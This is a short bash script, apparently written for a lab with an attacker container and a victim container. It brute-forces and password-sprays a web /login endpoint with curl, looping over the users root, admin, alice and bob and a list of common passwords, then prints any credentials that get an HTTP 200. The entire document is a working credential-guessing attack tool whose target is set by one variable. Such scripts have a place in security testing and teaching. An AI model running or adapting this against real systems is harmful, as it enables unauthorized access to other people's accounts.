#!/bin/bash
# Password guessing against the victim /login endpoint (run inside attacker container)
set -u
TARGET="${TARGET:-http://172.28.0.10}"

USERS=(root admin alice bob)
PASSWORDS=(123456 password admin letmein admin123 qwerty 12345678 abc123 password1 admin@123 iloveyou monkey dragon)

echo "[*] Brute force / password spraying against $TARGET/login"
for u in "${USERS[@]}"; do
    for p in "${PASSWORDS[@]}"; do
        code=$(curl -sS -o /dev/null -w '%{http_code}' -X POST "$TARGET/login" \
            --data-urlencode "username=$u" --data-urlencode "password=$p")
        printf '  %-6s / %-12s -> HTTP %s\n' "$u" "$p" "$code"
        if [ "$code" = "200" ]; then
            echo "[+] VALID CREDENTIALS FOUND: $u:$p"
        fi
        sleep 0.05
    done
done
